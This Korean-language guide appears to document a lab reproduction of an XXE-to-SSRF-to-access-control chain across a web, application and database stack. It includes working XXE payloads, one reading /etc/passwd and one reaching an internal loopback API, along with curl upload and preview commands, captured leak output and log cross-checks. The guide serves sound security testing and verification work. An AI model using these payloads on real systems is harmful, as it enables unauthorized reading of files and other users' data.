# XXE → SSRF → A01 End-to-End 수동 재현·교차검증 가이드

Attacker subnet → DMZ WEB(8081 Apache) → WAS(Tomcat /a01-vuln) → DB(MySQL)까지 **3-Tier 전체 경로**를
직접 재현하고 각 tier의 log와 DB를 교차 검증하는 복사-실행용 가이드다.
아래 "실측 결과" 블록은 모두 실제 랩에서 실행해 확인한 값이다(2026-11-29). 모든 트래픽은 랩 내부에서만 발생한다.

## 환경 / 좌표

| Tier | 이름 | Instance ID | Private IP | OS / 서비스 |
| --- | --- | --- | --- | --- |
| 로컬 | 내 PC | — | — | Windows 11 · PowerShell · AWS CLI v2(`ap-northeast-2`, 계정 481262720491) |
| Attacker | `diaglab-ec2-attacker-s1` | `i-0fb03b95104113ced` | 10.0.11.169 | RHEL 9.8 · curl/python3 (GUI 브라우저 없음) |
| WEB | `diaglab-ec2-web-s1` | `i-04714ab9baed81938` | 10.0.21.98 | RHEL 9.8 · Apache 2.4 :8081 |
| WAS | `diaglab-ec2-was-s1` | `i-057853dfe41081d67` | 10.0.31.203 | RHEL 9.8 · Tomcat :8080 · JDK 17 |
| DB | `diaglab-ec2-db-s1` | `i-041a84c4095f83119` | 10.0.41.83 | MySQL 8.4 · `agency_db` |

**컨텍스트**: 8081(취약)=`/a01-vuln`, 8082(패치)=`/a01-upload`. 테스트 계정 `labtester`(user_id=86, PARTNER).

```
[attacker 10.0.11.169]
      │  curl http://10.0.21.98:8081/a01-vuln/...
      ▼
[WEB  web-s1 Apache :8081]  ── /a01-vuln/internal → 403 (외부 차단)
      │  ProxyPass /a01-vuln → http://10.0.31.203:8080/a01-vuln
      ▼
[WAS  was-s1 Tomcat :8080 /a01-vuln]
      │  업로드/프리뷰 파싱 시 &xxe; 해석
      │  └─ SSRF: GET http://127.0.0.1:8080/a01-vuln/internal/project  (loopback → IP게이트 통과, 세션검사 없음)
      ▼
[DB   db-s1 MySQL]  projects(project_id=1, 소유자 user_id=2) 조회 → 응답이 preview 본문에 in-band 반사
```

> **중요**: WEB/WAS/DB는 전부 **private subnet**이라 로컬 Windows PC에서 직접 닿지 않는다. 반드시 **SSM Session Manager**로 각 인스턴스에 들어가서 실습한다. 공격 출발점은 **attacker instance**다.

---

## 1. 사전 준비 및 Instance 기동

### ① AWS Console에서 인스턴스 4개 Start (ap-northeast-2)
EC2 → 인스턴스에서 아래 4개를 선택 → **인스턴스 상태 → 인스턴스 시작**:
`diaglab-ec2-attacker-s1`, `diaglab-ec2-web-s1`, `diaglab-ec2-was-s1`, `diaglab-ec2-db-s1`.

로컬 PowerShell 상태 확인:
```powershell
aws ec2 describe-instances --filters "Name=tag:Name,Values=diaglab-ec2-attacker-s1,diaglab-ec2-web-s1,diaglab-ec2-was-s1,diaglab-ec2-db-s1" --query "Reservations[].Instances[].{Name:Tags[?Key=='Name']|[0].Value,Id:InstanceId,Priv:PrivateIpAddress,State:State.Name}" --output table
```
```
# 실측 결과
|  diaglab-ec2-attacker-s1 | i-0fb03b95104113ced | 10.0.11.169 | running |
|  diaglab-ec2-web-s1      | i-04714ab9baed81938 | 10.0.21.98  | running |
|  diaglab-ec2-was-s1      | i-057853dfe41081d67 | 10.0.31.203 | running |
|  diaglab-ec2-db-s1       | i-041a84c4095f83119 | 10.0.41.83  | running |
```

### ② 로컬 PC(PowerShell)에서 테스트 계정 비밀번호 확인
```powershell
Get-Content "$env:TEMP\sk-lab\lab-credentials.txt"
```
```
# 실측 결과
username : labtester
password : Xxe-Lab-2026!
role     : PARTNER
```

### ③ Private subnet 안내
WEB(10.0.21.98:8081)은 사설 서브넷이라 로컬 PC에서 직접 접근되지 않는다. **AWS Console → Systems Manager → Session Manager → 세션 시작 → `diaglab-ec2-attacker-s1`** 로 접속해 공격을 수행한다.
(로컬 CLI `aws ssm start-session`은 session-manager-plugin이 필요하며 현재 로컬엔 미설치 → Console 사용 권장.)

### ④ attacker 접속 직후 확인
```bash
cd /tmp
curl -s -o /dev/null -w "web-s1:8081 /login.html         -> %{http_code}\n" http://10.0.21.98:8081/login.html
curl -s -o /dev/null -w "web-s1:8081 /a01-vuln/documents  -> %{http_code}\n" http://10.0.21.98:8081/a01-vuln/documents
```
```
# 실측 결과
web-s1:8081 /login.html        -> 200
web-s1:8081 /a01-vuln/documents -> 401
```

---

## 2. 검증용 XML 파일 생성 (attacker `/tmp`)
```bash
cd /tmp
cat > /tmp/xxe-ssrf-inband.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE report [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/a01-vuln/internal/project?project_id=1">
]>
<report>
  <title>Security Audit Report</title>
  <content>&xxe;</content>
</report>
EOF
cat > /tmp/normal.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<report><title>사업 점검 결과 보고서</title><content>정상 업로드 확인용 실습 문서</content></report>
EOF
cat > /tmp/file.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE report [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<report><title>file test</title><content>&xxe;</content></report>
EOF
ls -l /tmp/*.xml
```
> SSRF 대상은 **WAS 기준 loopback** `http://127.0.0.1:8080/a01-vuln/internal/project`다(attacker가 직접 넣는 외부주소가 아님). 그래야 WAS 자신이 보내는 요청이 되어 내부 IP게이트를 통과한다.

---

## 3. 단계별 실행 (attacker `/tmp`, 대상 `http://10.0.21.98:8081`)

### a) Browser UI 재현(참고)
attacker에는 GUI 브라우저가 없다. 브라우저로 보려면 로컬 PC에서 SSM 포트포워딩(플러그인 필요) 후 `http://localhost:8081/login.html`을 연다. 흐름은 **login.html 로그인 → upload.html 업로드 → documents.html에서 `미리보기` 클릭**이며, 미리보기 `<pre>` 영역에 유출 데이터가 그대로 출력된다. 아래 b)의 curl이 동일 동작을 헤더/쿠키까지 재현한 검증본이다.

### b) SSM CLI(curl) 재현 — 실측
```bash
WEB=http://10.0.21.98:8081

# 1) 로그인 → 쿠키 저장
curl -s -i -c /tmp/vuln.cookies --data 'username=labtester&password=Xxe-Lab-2026!' "$WEB/a01-vuln/login" | grep -iE '^HTTP/|^set-cookie:|LOGIN_OK|user_id=|role='

# 2) 악성 XML 업로드 → doc_id 추출
R=$(curl -s -b /tmp/vuln.cookies -F 'project_id=1' -F 'file=@/tmp/xxe-ssrf-inband.xml;type=text/xml' "$WEB/a01-vuln/upload")
echo "$R"; DOC=$(echo "$R" | awk -F= '/doc_id/{print $2}'); echo "DOC_ID=$DOC"

# 3) 미리보기 → in-band 유출 (브라우저와 동일 헤더)
curl -s -b /tmp/vuln.cookies -H "X-Document-Preview: 1" -H "Origin: $WEB" -H "Referer: $WEB/documents.html" \
     --data "doc_id=$DOC" -w "\n[HTTP %{http_code}]\n" "$WEB/a01-vuln/preview"
```
```
# 실측 결과
HTTP/1.1 200
Set-Cookie: JSESSIONID=CA3D8F77EB5620C17CB18C312D2E0B1A; Path=/a01-vuln; HttpOnly
LOGIN_OK
user_id=86
role=PARTNER

UPLOAD_OK
doc_id=99
project_id=1
xml_root=report
DOC_ID=99

제목: Security Audit Report
내용: PROJECT_OK
project_id=1
project_code=PRJ-2026-001
project_name=차세대 공공 클라우드 통합 인프라 구축
[HTTP 200]
```
> 미리보기 응답에 **타 사용자(user_id=2) 소유 project_id=1**의 `project_code`/`project_name`이 그대로 반사 = in-band DB 유출.

### 대조 검증 3종 — 실측
```bash
# (E2E-1) WEB tier가 내부 API 외부 직접 접근 차단
curl -s -o /dev/null -w "internal direct -> %{http_code}\n" "http://10.0.21.98:8081/a01-vuln/internal/project?project_id=1"
# file:// 업로드 차단
curl -s -b /tmp/vuln.cookies -F 'project_id=1' -F 'file=@/tmp/file.xml;type=text/xml' -w "file:// upload -> %{http_code}\n" "http://10.0.21.98:8081/a01-vuln/upload"
# 패치본 8082 업로드 차단
curl -s -c /tmp/a01.cookies --data 'username=labtester&password=Xxe-Lab-2026!' "http://10.0.21.98:8082/a01-upload/login" >/dev/null
curl -s -b /tmp/a01.cookies -F 'project_id=1' -F 'file=@/tmp/xxe-ssrf-inband.xml;type=text/xml' -w "8082 upload -> %{http_code}\n" "http://10.0.21.98:8082/a01-upload/upload"
```
```
# 실측 결과
internal direct -> 403
file:// upload  -> 400
8082 upload     -> 400
```

---

## 4. 3-Tier 백엔드 Log · DB 교차 검증 (WEB → WAS → DB)

각 인스턴스는 **SSM Session Manager**로 접속(ssm-user). log/업로드 디렉터리는 `tomcat`/`root` 소유라 `sudo` 필요(SSM 기본 passwordless sudo).

### 4-1) [WEB] Apache access log — `diaglab-ec2-web-s1`
```bash
sudo grep "10.0.11.169" /var/log/httpd/access_log | grep "a01-vuln" | tail -8
```
```
# 실측 결과 (attacker IP에서 발생한 WEB tier 기록)
10.0.11.169 ... "GET  /a01-vuln/internal/project?project_id=1 HTTP/1.1" 403 199   ← WEB tier 차단
10.0.11.169 ... "POST /a01-vuln/login HTTP/1.1"    200 48
10.0.11.169 ... "POST /a01-vuln/upload HTTP/1.1"   201 49
10.0.11.169 ... "GET  /a01-vuln/documents HTTP/1.1" 200 1336
10.0.11.169 ... "POST /a01-vuln/preview HTTP/1.1"  200 154  "http://10.0.21.98:8081/documents.html"
10.0.11.169 ... "POST /a01-vuln/upload HTTP/1.1"   400 12   ← file:// 차단
```

### 4-2) [WAS] Tomcat access log + 디스크 원본 — `diaglab-ec2-was-s1`
```bash
LOG=/var/log/tomcat/localhost_access_log.$(date +%F).txt
# web-s1(10.0.21.98)에서 전달된 요청
sudo grep "^10.0.21.98" "$LOG" | grep -E "/a01-vuln/(login|upload|preview|documents)" | tail -6
# 각 시점 직후 127.0.0.1에서 발생한 SSRF 내부 요청 (업로드시점 + 미리보기시점)
sudo grep "^127.0.0.1" "$LOG" | grep "a01-vuln/internal/project" | tail -4
```
```
# 실측 결과
10.0.21.98 ... "POST /a01-vuln/login HTTP/1.1"    200 48
10.0.21.98 ... "POST /a01-vuln/upload HTTP/1.1"   201 49
10.0.21.98 ... "GET  /a01-vuln/documents HTTP/1.1" 200 1336
10.0.21.98 ... "POST /a01-vuln/preview HTTP/1.1"  200 154
127.0.0.1  ... "GET /a01-vuln/internal/project?project_id=1 HTTP/1.1" 200 117   ← 업로드 시점 blind SSRF
127.0.0.1  ... "GET /a01-vuln/internal/project?project_id=1 HTTP/1.1" 200 117   ← 미리보기 시점 in-band SSRF
```
> WEB(Apache)는 외부 출발 `/internal`을 403으로 막지만, WAS 자신이 보낸 요청은 출발지가 `127.0.0.1`이라 200 통과 = SSRF가 IP게이트를 우회한 결정적 증거.
```bash
# 디스크 원본에 &xxe; 리터럴 보존
NF=$(sudo bash -c 'ls -t /var/lib/tomcat/diaglab/uploads/*.xml | head -1'); echo "$NF"
sudo grep -n '&xxe;' "$NF"
```
```
# 실측 결과
/var/lib/tomcat/diaglab/uploads/document-....xml
7:  <content>&xxe;</content>
```

### 4-3) [DB] 교차 검증 — `diaglab-ec2-db-s1`
```bash
sudo mysql -u root agency_db -e "
SELECT doc_id, project_id, user_id, file_name, status FROM documents WHERE user_id=86 ORDER BY doc_id DESC LIMIT 5;
SELECT project_id, project_code, project_name, user_id AS owner FROM projects WHERE project_id=1;
SELECT 86 AS previewer, (SELECT user_id FROM projects WHERE project_id=1) AS project1_owner;"
```
```
# 실측 결과
doc_id  project_id  user_id  file_name              status
99      1           86       xxe-ssrf-inband.xml    SUBMITTED
...
project_id  project_code   project_name                        owner
1           PRJ-2026-001   차세대 공공 클라우드 통합 인프라 구축    2
previewer  project1_owner
86         2
```
> **A01 입증**: 미리보기를 한 `labtester(86)`는 `project_id=1`의 소유자(`2`)가 아니다. 그런데도 해당 사업 데이터를 반사받았다.

---

## 5. 검증 종료 후 정리

### 5-1) attacker 임시 파일 삭제
```bash
rm -f /tmp/xxe-ssrf-inband.xml /tmp/normal.xml /tmp/file.xml /tmp/vuln.cookies /tmp/a01.cookies
ls /tmp/*.xml /tmp/*.cookies 2>/dev/null || echo cleaned
```
> 배포물(web-s1의 8081 UI·Apache 설정, was-s1의 `/a01-vuln`), `labtester` 계정, 업로드 테스트 문서는 재현을 위해 보존된다. 완전 제거를 원하면 요청.
> web-s1 원본은 `/etc/httpd/conf.d/xml-secure-8081.conf.bak-*`, `/var/www/html/*.html.bak-*`로 백업돼 있다.

### 5-2) 추가 과금 방지 — 인스턴스 4개 Stop
AWS Console → EC2에서 attacker/web/was/db 4개 선택 → **인스턴스 중지**. 로컬 PowerShell 대안:
```powershell
aws ec2 stop-instances --instance-ids i-0fb03b95104113ced i-04714ab9baed81938 i-057853dfe41081d67 i-041a84c4095f83119 --query "StoppingInstances[].{Id:InstanceId,State:CurrentState.Name}" --output table
```
> 중지해도 배포물·DB·업로드·계정·백업은 EBS에 보존된다.
